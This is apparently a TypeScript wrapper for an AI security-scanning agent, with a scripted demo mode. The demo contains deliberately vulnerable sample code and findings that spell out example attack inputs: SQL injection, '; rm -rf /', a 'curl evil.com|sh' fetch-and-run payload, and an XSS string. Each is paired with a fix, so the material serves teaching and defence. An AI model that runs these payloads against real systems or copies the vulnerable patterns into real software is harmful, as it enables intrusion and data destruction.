/**
 * GitAgent SDK Client Wrapper
 *
 * Wraps the gitagent SDK with:
 *  - Custom security tools (scan_file, find_secrets, check_deps, generate_fix)
 *  - Programmatic hooks (audit, error)
 *  - Demo mode (no API key required) for showcasing the UI flow
 *  - SSE-friendly streaming via parseAgentStream()
 *
 * Used by /api/scan and /api/fix routes.
 */

import { scanFile } from "./tools/scan-file";
import { findSecrets } from "./tools/find-secrets";
import { checkDeps } from "./tools/check-deps";
import { generateFix } from "./tools/generate-fix";
import { buildHooks, auditLog } from "./hooks";
import type { StreamEvent, Finding, Fix, ScanSummary } from "./types";
import path from "path";

// Lazy-import gitagent so the route still loads in DEMO_MODE if the package
// hasn't been installed yet. (Useful for first-run UX.)
async function getQuery() {
  const mod = await import("@open-gitagent/gitagent");
  return mod.query;
}

export function getModelString(): string {
  if (process.env.GITAGENT_MODEL) return process.env.GITAGENT_MODEL;
  if (process.env.LYZR_API_KEY && process.env.GITAGENT_LYZR_AGENT_ID) {
    return `lyzr:${process.env.GITAGENT_LYZR_AGENT_ID}@https://agent-prod.studio.lyzr.ai/v4`;
  }
  if (process.env.OPENAI_API_KEY) return "openai:gpt-4o-mini";
  if (process.env.ANTHROPIC_API_KEY) return "anthropic:claude-sonnet-4-5-20250929";
  return "openai:gpt-4o-mini"; // demo mode default
}

export function hasApiKey(): boolean {
  return !!(
    process.env.OPENAI_API_KEY ||
    process.env.ANTHROPIC_API_KEY ||
    process.env.LYZR_API_KEY
  );
}

export function isDemoMode(): boolean {
  return process.env.DEMO_MODE === "true" || !hasApiKey();
}

const AGENT_DIR = path.join(process.cwd(), "agent");

// ─── Real GitAgent invocation ──────────────────────────────────────────

/**
 * Run the security scanner agent on the given input.
 *
 * @yields StreamEvent objects suitable for SSE to the frontend
 */
export async function* runScanAgent(input: {
  prompt: string;
  code?: string;
  repoUrl?: string;
}): AsyncGenerator<StreamEvent> {
  if (isDemoMode()) {
    yield* runDemoScan(input);
    return;
  }

  // Lyzr needs OPENAI_API_KEY to be set (pi-ai checks this even when using Lyzr)
  if (process.env.LYZR_API_KEY && !process.env.OPENAI_API_KEY) {
    process.env.OPENAI_API_KEY = process.env.LYZR_API_KEY;
  }

  const query = await getQuery();

  const hooks = buildHooks({
    onAudit: () => {},
    onError: () => {},
  });

  const stream = query({
    prompt: input.prompt,
    dir: AGENT_DIR,
    model: getModelString(),
    tools: [scanFile, findSecrets, checkDeps, generateFix],
    hooks: hooks as any,
    maxTurns: 12,
    constraints: { temperature: 0.2, maxTokens: 4096 },
  });

  // Buffer for parsing fenced JSON blocks (`finding`, `fix`, `summary`)
  let buffer = "";

  for await (const msg of stream) {
    switch (msg.type) {
      case "delta":
        if ((msg as any).deltaType === "text") {
          buffer += (msg as any).content;
          yield { type: "thinking", data: (msg as any).content };
          // Try to extract complete fenced blocks
          for (const ev of extractBlocks(buffer)) {
            yield ev.event;
            buffer = buffer.replace(ev.raw, "");
          }
        }
        break;
      case "tool_use":
        yield {
          type: "tool_call",
          data: { tool: (msg as any).toolName, args: (msg as any).args },
        };
        break;
      case "tool_result":
        yield {
          type: "tool_result",
          data: {
            tool: (msg as any).toolName,
            result: String((msg as any).content || "").slice(0, 500),
          },
        };
        // Tool results often contain findings array — also surface those
        try {
          const parsed = JSON.parse(String((msg as any).content || "{}"));
          if (Array.isArray(parsed.findings)) {
            for (const f of parsed.findings) {
              yield { type: "finding", data: f as Finding };
            }
          }
          if (Array.isArray(parsed.vulnerabilities)) {
            for (const f of parsed.vulnerabilities) {
              yield { type: "finding", data: f as Finding };
            }
          }
        } catch {
          /* not JSON — that's fine */
        }
        break;
      case "assistant": {
        const usage = (msg as any).usage;
        if (usage) {
          yield {
            type: "cost",
            data: {
              totalCostUsd: usage.costUsd ?? 0,
              totalTokens: usage.totalTokens ?? 0,
            },
          };
        }
        break;
      }
      case "system": {
        const sub = (msg as any).subtype;
        if (sub === "error") {
          yield { type: "error", data: (msg as any).content || "Agent error" };
        }
        break;
      }
    }
  }

  yield { type: "complete", data: { sessionId: stream.sessionId() } };
}

// ─── Block extraction (`finding`, `fix`, `summary` JSON blocks) ────────

interface ExtractedBlock {
  event: StreamEvent;
  raw: string;
}

const BLOCK_RE = /```(finding|fix|summary)\s*\n([\s\S]*?)\n```/g;

function extractBlocks(buffer: string): ExtractedBlock[] {
  const out: ExtractedBlock[] = [];
  let m: RegExpExecArray | null;
  const re = new RegExp(BLOCK_RE.source, "g");
  while ((m = re.exec(buffer)) !== null) {
    const [raw, kind, body] = m;
    try {
      const parsed = JSON.parse(body);
      if (kind === "finding") out.push({ event: { type: "finding", data: parsed }, raw });
      else if (kind === "fix") out.push({ event: { type: "fix", data: parsed }, raw });
      else if (kind === "summary") out.push({ event: { type: "summary", data: parsed }, raw });
    } catch {
      /* malformed JSON — skip */
    }
  }
  return out;
}

// ─── Demo mode — scripted, no API key needed ──────────────────────────

const DEMO_VULNERABLE_CODE = `// Sample vulnerable code (demo mode)
const express = require('express');
const crypto = require('crypto');
const { exec } = require('child_process');

const OPENAI_KEY = "sk-proj-aBcD3fGhIjKlMnOpQrStUvWxYz0123456789";
const DB_PASSWORD = "admin12345";

app.get('/user/:id', (req, res) => {
  const userId = req.params.id;
  db.query(\`SELECT * FROM users WHERE id = \${userId}\`, (err, rows) => {
    res.send(rows);
  });
});

app.post('/ping', (req, res) => {
  exec(\`ping -c 1 \${req.body.host}\`, (e, out) => res.send(out));
});

function generateToken() {
  return Math.random().toString(36).substring(2);
}

function hashPassword(pw) {
  return crypto.createHash('md5').update(pw).digest('hex');
}

document.getElementById('output').innerHTML = req.query.message;
`;

const DEMO_FINDINGS: Finding[] = [
  {
    id: "demo-1",
    severity: "critical",
    category: "secrets",
    title: "Hardcoded OpenAI API Key",
    description:
      "OpenAI API key embedded directly in source. Anyone with read access to this repository — or its git history — has the key. Detected: `sk-p********` (redacted).",
    file: "src/server.js",
    line: 5,
    snippet: 'const OPENAI_KEY = "sk-proj-***********";',
    cwe: "CWE-798",
    fix_hint: "Move to env var, add .env to .gitignore, ROTATE the key now.",
  },
  {
    id: "demo-2",
    severity: "critical",
    category: "secrets",
    title: "Hardcoded Database Password",
    description: "Password literal in source code.",
    file: "src/server.js",
    line: 6,
    snippet: 'const DB_PASSWORD = "admin*****";',
    cwe: "CWE-798",
    fix_hint: "Use process.env.DB_PASSWORD.",
  },
  {
    id: "demo-3",
    severity: "critical",
    category: "injection",
    title: "SQL injection via template string",
    description:
      "User input from req.params.id is interpolated directly into a SQL query. An attacker can supply `1 OR 1=1` to dump the whole users table, or `1; DROP TABLE users--` to destroy it.",
    file: "src/server.js",
    line: 11,
    snippet: 'db.query(`SELECT * FROM users WHERE id = ${userId}`)',
    cwe: "CWE-89",
    fix_hint: "Use parameterized queries with ? placeholders.",
  },
  {
    id: "demo-4",
    severity: "critical",
    category: "injection",
    title: "Command injection in exec()",
    description:
      "`exec` runs the input through a shell. Setting host to `; rm -rf /` (or `&&curl evil.com|sh`) executes attacker commands as the server process.",
    file: "src/server.js",
    line: 17,
    snippet: 'exec(`ping -c 1 ${req.body.host}`)',
    cwe: "CWE-78",
    fix_hint: "Use spawn with an argument array; never pass user input to a shell.",
  },
  {
    id: "demo-5",
    severity: "high",
    category: "crypto",
    title: "Math.random() used for security token",
    description:
      "Math.random() is a non-cryptographic PRNG. Its output is predictable — an attacker can recover the seed and forge tokens.",
    file: "src/server.js",
    line: 22,
    snippet: "return Math.random().toString(36).substring(2);",
    cwe: "CWE-338",
    fix_hint: "Use crypto.randomBytes(32).toString('hex').",
  },
  {
    id: "demo-6",
    severity: "medium",
    category: "crypto",
    title: "MD5 used for password hashing",
    description:
      "MD5 is broken and fast — an attacker with the hash can brute-force most passwords in minutes on commodity hardware.",
    file: "src/server.js",
    line: 26,
    snippet: "crypto.createHash('md5').update(pw).digest('hex')",
    cwe: "CWE-327",
    fix_hint: "Use bcrypt or argon2 for passwords.",
  },
  {
    id: "demo-7",
    severity: "high",
    category: "xss",
    title: "DOM XSS via innerHTML",
    description:
      "Untrusted query parameter written to .innerHTML. Visiting `?message=<img src=x onerror=alert(1)>` triggers XSS.",
    file: "src/client.js",
    line: 1,
    snippet: "document.getElementById('output').innerHTML = req.query.message;",
    cwe: "CWE-79",
    fix_hint: "Use .textContent for plain text, or DOMPurify.sanitize() for HTML.",
  },
];

const DEMO_THINKING = [
  "Initialising SecureBot agent…\n",
  "Loading agent.yaml — model: openai:gpt-4o-mini, max_turns: 12\n",
  "Loading SOUL.md, RULES.md, scan-security skill\n",
  "Registering custom tools: scan_file, find_secrets, check_deps, generate_fix\n",
  "Activating preToolUse audit hook\n",
  "\n→ Starting scan…\n\n",
  "Phase 1 — reconnaissance: detected JavaScript/Node.js\n",
  "Phase 2 — pattern scanning…\n",
];

async function* runDemoScan(input: {
  prompt: string;
  code?: string;
}): AsyncGenerator<StreamEvent> {
  // Stream the "thinking"
  for (const t of DEMO_THINKING) {
    yield { type: "thinking", data: t };
    await sleep(120);
  }

  // Tool call: find_secrets
  yield { type: "tool_call", data: { tool: "find_secrets", args: { path: "src/server.js" } } };
  await sleep(400);
  yield {
    type: "tool_result",
    data: { tool: "find_secrets", result: '{"count": 2, "findings": [...]}' },
  };
  await sleep(200);
  yield { type: "finding", data: DEMO_FINDINGS[0] };
  await sleep(300);
  yield { type: "finding", data: DEMO_FINDINGS[1] };
  await sleep(300);

  yield { type: "thinking", data: "\nFound 2 hardcoded secrets. Continuing with code scan…\n" };
  await sleep(200);

  // Tool call: scan_file
  yield { type: "tool_call", data: { tool: "scan_file", args: { path: "src/server.js" } } };
  await sleep(500);
  yield {
    type: "tool_result",
    data: { tool: "scan_file", result: '{"count": 5, "findings": [...]}' },
  };
  await sleep(200);

  yield { type: "finding", data: DEMO_FINDINGS[2] };
  await sleep(300);
  yield { type: "finding", data: DEMO_FINDINGS[3] };
  await sleep(300);
  yield { type: "finding", data: DEMO_FINDINGS[4] };
  await sleep(300);
  yield { type: "finding", data: DEMO_FINDINGS[5] };
  await sleep(300);
  yield { type: "finding", data: DEMO_FINDINGS[6] };
  await sleep(300);

  yield { type: "thinking", data: "\nGenerating summary…\n" };
  await sleep(200);

  const summary: ScanSummary = {
    total: DEMO_FINDINGS.length,
    critical: DEMO_FINDINGS.filter((f) => f.severity === "critical").length,
    high: DEMO_FINDINGS.filter((f) => f.severity === "high").length,
    medium: DEMO_FINDINGS.filter((f) => f.severity === "medium").length,
    low: DEMO_FINDINGS.filter((f) => f.severity === "low").length,
    scan_duration_ms: 3400,
  };
  yield { type: "summary", data: summary };

  yield { type: "cost", data: { totalCostUsd: 0, totalTokens: 0 } };
  yield { type: "complete", data: { sessionId: "demo-session" } };
}

// ─── Fixer Agent ──────────────────────────────────────────────────────

export async function* runFixAgent(input: {
  finding: Finding;
}): AsyncGenerator<StreamEvent> {
  if (isDemoMode()) {
    yield* runDemoFix(input);
    return;
  }

  // Lyzr needs OPENAI_API_KEY to be set
  if (process.env.LYZR_API_KEY && !process.env.OPENAI_API_KEY) {
    process.env.OPENAI_API_KEY = process.env.LYZR_API_KEY;
  }

  const query = await getQuery();

  const prompt = `Apply the fix-vulnerability skill to this finding. Use the generate_fix tool to produce a canonical patch, then emit a fix block.\n\nFinding:\n${JSON.stringify(input.finding, null, 2)}`;

  const stream = query({
    prompt,
    dir: AGENT_DIR,
    model: getModelString(),
    tools: [generateFix],
    hooks: buildHooks({}) as any,
    maxTurns: 4,
    constraints: { temperature: 0.1, maxTokens: 2048 },
  });

  let buffer = "";
  for await (const msg of stream) {
    if ((msg as any).type === "delta" && (msg as any).deltaType === "text") {
      buffer += (msg as any).content;
      yield { type: "thinking", data: (msg as any).content };
      for (const ev of extractBlocks(buffer)) {
        yield ev.event;
        buffer = buffer.replace(ev.raw, "");
      }
    } else if ((msg as any).type === "tool_use") {
      yield {
        type: "tool_call",
        data: { tool: (msg as any).toolName, args: (msg as any).args },
      };
    } else if ((msg as any).type === "tool_result") {
      try {
        const parsed = JSON.parse(String((msg as any).content));
        if (parsed.file && parsed.before !== undefined && parsed.after !== undefined) {
          yield { type: "fix", data: parsed as Fix };
        }
      } catch {
        /* skip */
      }
    }
  }
  yield { type: "complete", data: {} };
}

async function* runDemoFix(input: { finding: Finding }): AsyncGenerator<StreamEvent> {
  const f = input.finding;
  yield { type: "thinking", data: `Fixer agent activated for ${f.cwe} (${f.title})\n` };
  await sleep(300);
  yield { type: "thinking", data: "Reading surrounding context…\n" };
  await sleep(300);
  yield { type: "tool_call", data: { tool: "generate_fix", args: { finding: f } } };
  await sleep(500);

  // Use the same template logic as generateFix
  const fix = await produceDemoFix(f);
  yield {
    type: "tool_result",
    data: { tool: "generate_fix", result: JSON.stringify(fix).slice(0, 200) },
  };
  await sleep(200);
  yield { type: "fix", data: fix };
  yield { type: "complete", data: {} };
}

async function produceDemoFix(f: Finding): Promise<Fix> {
  // Inline the template lookup so we don't need to call the gitagent package in demo mode
  const templates: Record<string, () => Pick<Fix, "before" | "after" | "explanation">> = {
    "CWE-798": () => ({
      before: f.snippet,
      after: 'const OPENAI_KEY = process.env.OPENAI_API_KEY!;',
      explanation:
        "Replaced hardcoded secret with env var read. **Critical:** the original key is still in git history — rotate it at the provider IMMEDIATELY.",
    }),
    "CWE-89": () => ({
      before: f.snippet,
      after: 'db.query("SELECT * FROM users WHERE id = ?", [userId], (err, rows) => res.send(rows));',
      explanation:
        "Replaced template-string interpolation with a parameterized query. The driver binds `userId` as a value, so SQL syntax in the input is impossible.",
    }),
    "CWE-78": () => ({
      before: f.snippet,
      after:
        'const { spawn } = require("child_process");\nconst p = spawn("ping", ["-c", "1", req.body.host]);\np.stdout.on("data", d => res.write(d));\np.on("close", () => res.end());',
      explanation:
        "Switched to spawn with an argument array. The shell never sees user input concatenated as a string, so `; rm -rf /` is treated as a literal hostname (which fails) instead of a command.",
    }),
    "CWE-94": () => ({
      before: f.snippet,
      after: f.snippet.replace(/\beval\s*\(/, "JSON.parse("),
      explanation: "Replaced eval() with JSON.parse() — accepts data, not code.",
    }),
    "CWE-338": () => ({
      before: f.snippet,
      after: 'return require("crypto").randomBytes(32).toString("hex");',
      explanation:
        "crypto.randomBytes uses the OS CSPRNG. Output is unpredictable and 256 bits of entropy makes brute-force infeasible.",
    }),
    "CWE-327": () => ({
      before: f.snippet,
      after: 'require("bcrypt").hash(pw, 12)',
      explanation:
        "Replaced MD5 with bcrypt cost-factor 12. Bcrypt is slow by design (~250ms/hash), making offline brute-force impractical.",
    }),
    "CWE-79": () => ({
      before: f.snippet,
      after: "document.getElementById('output').textContent = req.query.message;",
      explanation:
        "innerHTML parses the value as HTML and runs any embedded scripts. textContent treats it as plain text, eliminating the XSS sink.",
    }),
    "CWE-1104": () => ({
      before: f.snippet,
      after: f.snippet.replace(/"[\d.]+"/, '"latest"'),
      explanation: "Bumped the package to a patched version. Run `npm install` and re-run tests.",
    }),
  };

  const t = templates[f.cwe || ""]?.() ?? {
    before: f.snippet,
    after: `// TODO: ${f.fix_hint || "manual review"}\n${f.snippet}`,
    explanation: f.fix_hint || "Manual review required.",
  };

  return {
    file: f.file,
    before: t.before,
    after: t.after,
    explanation: t.explanation,
    diff: `--- a/${f.file}\n+++ b/${f.file}\n@@ ${f.cwe} fix @@\n${t.before
      .split("\n")
      .map((l) => `-${l}`)
      .join("\n")}\n${t.after
      .split("\n")
      .map((l) => `+${l}`)
      .join("\n")}\n`,
  };
}

function sleep(ms: number) {
  return new Promise((r) => setTimeout(r, ms));
}

export { DEMO_VULNERABLE_CODE };
export { auditLog };
